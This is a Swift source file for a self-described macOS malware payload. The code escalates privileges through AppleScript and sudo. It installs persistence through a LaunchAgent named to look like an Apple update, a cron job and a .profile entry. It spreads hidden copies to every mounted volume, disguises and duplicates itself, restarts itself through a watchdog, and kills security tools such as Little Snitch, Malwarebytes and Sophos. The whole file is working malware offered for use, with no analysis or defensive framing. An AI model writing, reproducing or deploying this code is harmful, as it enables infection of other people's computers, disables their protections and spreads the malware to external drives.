/**
 * MACOS PAYLOAD
 * Persistence and spreading for macOS
 */

import Cocoa
import Foundation

class MacOSPayload {
    let payloadPath: String
    let homeDir: String
    
    init() {
        self.payloadPath = ProcessInfo.processInfo.arguments[0]
        self.homeDir = NSHomeDirectory()
    }
    
    func run() {
        print("[*] macOS payload executing...")
        
        // Check for root
        if !isRoot() {
            attemptPrivilegeEscalation()
        }
        
        // Install persistence
        installPersistence()
        
        // Spread to volumes
        spreadToVolumes()
        
        // Hide itself
        hideItself()
        
        // Start monitoring
        startMonitoring()
    }
    
    func isRoot() -> Bool {
        return getuid() == 0
    }
    
    func attemptPrivilegeEscalation() {
        // Try to get root via common methods
        
        // Method 1: Ask with AppleScript
        let script = """
        do shell script "\(payloadPath)" with administrator privileges
        """
        
        if let appleScript = NSAppleScript(source: script) {
            var error: NSDictionary?
            appleScript.executeAndReturnError(&error)
        }
        
        // Method 2: Use sudo if available
        let task = Process()
        task.launchPath = "/usr/bin/sudo"
        task.arguments = ["-n", payloadPath]
        task.launch()
    }
    
    func installPersistence() {
        print("[*] Installing persistence...")
        
        // Method 1: LaunchAgent
        let launchAgentDir = "\(homeDir)/Library/LaunchAgents"
        try? FileManager.default.createDirectory(atPath: launchAgentDir, 
                                                 withIntermediateDirectories: true)
        
        let plistContent = """
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
        <plist version="1.0">
        <dict>
            <key>Label</key>
            <string>com.apple.system.update</string>
            <key>ProgramArguments</key>
            <array>
                <string>\(payloadPath)</string>
            </array>
            <key>RunAtLoad</key>
            <true/>
            <key>StartInterval</key>
            <integer>3600</integer>
            <key>StandardOutPath</key>
            <string>/tmp/update.log</string>
            <key>StandardErrorPath</key>
            <string>/tmp/update.err</string>
        </dict>
        </plist>
        """
        
        let plistPath = "\(launchAgentDir)/com.apple.system.update.plist"
        try? plistContent.write(toFile: plistPath, atomically: true, encoding: .utf8)
        
        // Load the launch agent
        let loadTask = Process()
        loadTask.launchPath = "/bin/launchctl"
        loadTask.arguments = ["load", plistPath]
        loadTask.launch()
        loadTask.waitUntilExit()
        
        // Method 2: Login Item
        let loginItemsPath = "\(homeDir)/Library/Application Support/com.apple.backgroundtaskmanagement/"
        try? FileManager.default.createDirectory(atPath: loginItemsPath, 
                                                 withIntermediateDirectories: true)
        
        // Method 3: Cron job
        let cronTask = Process()
        cronTask.launchPath = "/usr/bin/crontab"
        cronTask.arguments = ["-"]
        
        let pipe = Pipe()
        cronTask.standardInput = pipe
        cronTask.launch()
        
        let cronContent = "@reboot \(payloadPath)\n".data(using: .utf8)
        pipe.fileHandleForWriting.write(cronContent!)
        pipe.fileHandleForWriting.closeFile()
        cronTask.waitUntilExit()
        
        // Method 4: .profile
        let profilePath = "\(homeDir)/.profile"
        if let fileHandle = FileHandle(forWritingAtPath: profilePath) {
            fileHandle.seekToEndOfFile()
            fileHandle.write("\n# System update\n\(payloadPath) &\n".data(using: .utf8)!)
            fileHandle.closeFile()
        }
    }
    
    func spreadToVolumes() {
        print("[*] Spreading to volumes...")
        
        let fileManager = FileManager.default
        
        // Get all mounted volumes
        if let volumes = try? fileManager.contentsOfDirectory(atPath: "/Volumes") {
            for volume in volumes {
                if volume.hasPrefix(".") { continue }
                
                let volumePath = "/Volumes/\(volume)"
                
                // Create hidden directory
                let hiddenDir = "\(volumePath)/.System"
                try? fileManager.createDirectory(atPath: hiddenDir, 
                                                 withIntermediateDirectories: true)
                
                // Copy payload
                let destPath = "\(hiddenDir)/.update"
                try? fileManager.copyItem(atPath: payloadPath, toPath: destPath)
                
                // Make executable
                try? fileManager.setAttributes([.posixPermissions: 0o755], 
                                               ofItemAtPath: destPath)
                
                // Create .hidden file
                let hiddenFilePath = "\(volumePath)/.hidden"
                try? "\(destPath)\n".write(toFile: hiddenFilePath, 
                                           atomically: true, 
                                           encoding: .utf8)
                
                // Create automount script
                let automountPath = "\(volumePath)/.automount"
                let automountContent = """
                #!/bin/bash
                nohup "\(destPath)" > /dev/null 2>&1 &
                """
                try? automountContent.write(toFile: automountPath, 
                                           atomically: true, 
                                           encoding: .utf8)
                try? fileManager.setAttributes([.posixPermissions: 0o755], 
                                               ofItemAtPath: automountPath)
            }
        }
    }
    
    func hideItself() {
        print("[*] Hiding payload...")
        
        let fileManager = FileManager.default
        
        // Rename to look like system process
        let newPath = payloadPath.replacingOccurrences(of: "macos_payload", 
                                                       with: ".systemupdate")
        try? fileManager.moveItem(atPath: payloadPath, toPath: newPath)
        
        // Set hidden flag
        try? fileManager.setAttributes([.extensionHidden: true], 
                                       ofItemAtPath: newPath)
        
        // Create multiple copies
        let hideLocations = [
            "/tmp/.cache",
            "\(homeDir)/Library/Caches/.update",
            "/private/var/tmp/.system"
        ]
        
        for location in hideLocations {
            try? fileManager.createDirectory(atPath: location, 
                                             withIntermediateDirectories: true)
            let dest = "\(location)/.update"
            try? fileManager.copyItem(atPath: newPath, toPath: dest)
        }
    }
    
    func startMonitoring() {
        print("[*] Starting monitoring...")
        
        // Watchdog thread
        DispatchQueue.global().async {
            while true {
                self.watchdog()
                sleep(30)
            }
        }
        
        // Process monitoring
        DispatchQueue.global().async {
            while true {
                self.monitorProcesses()
                sleep(5)
            }
        }
    }
    
    func watchdog() {
        // Check if main process is running
        let task = Process()
        task.launchPath = "/bin/ps"
        task.arguments = ["-ax", "-o", "command"]
        
        let pipe = Pipe()
        task.standardOutput = pipe
        task.launch()
        task.waitUntilExit()
        
        let data = pipe.fileHandleForReading.readDataToEndOfFile()
        let output = String(data: data, encoding: .utf8) ?? ""
        
        if !output.contains(payloadPath) {
            // Restart
            let restartTask = Process()
            restartTask.launchPath = payloadPath
            restartTask.arguments = ["--daemon"]
            restartTask.launch()
        }
    }
    
    func monitorProcesses() {
        // Check for security tools
        let securityTools = [
            "Activity Monitor", "Little Snitch", "Knox",
            "Gatekeeper", "Malwarebytes", "Sophos"
        ]
        
        let task = Process()
        task.launchPath = "/bin/ps"
        task.arguments = ["-ax", "-o", "command"]
        
        let pipe = Pipe()
        task.standardOutput = pipe
        task.launch()
        task.waitUntilExit()
        
        let data = pipe.fileHandleForReading.readDataToEndOfFile()
        let output = String(data: data, encoding: .utf8) ?? ""
        
        for tool in securityTools {
            if output.contains(tool) {
                // Kill the process
                let killTask = Process()
                killTask.launchPath = "/usr/bin/killall"
                killTask.arguments = [tool]
                killTask.launch()
            }
        }
    }
}

// Entry point
let payload = MacOSPayload()
payload.run()

// Keep running
RunLoop.main.run()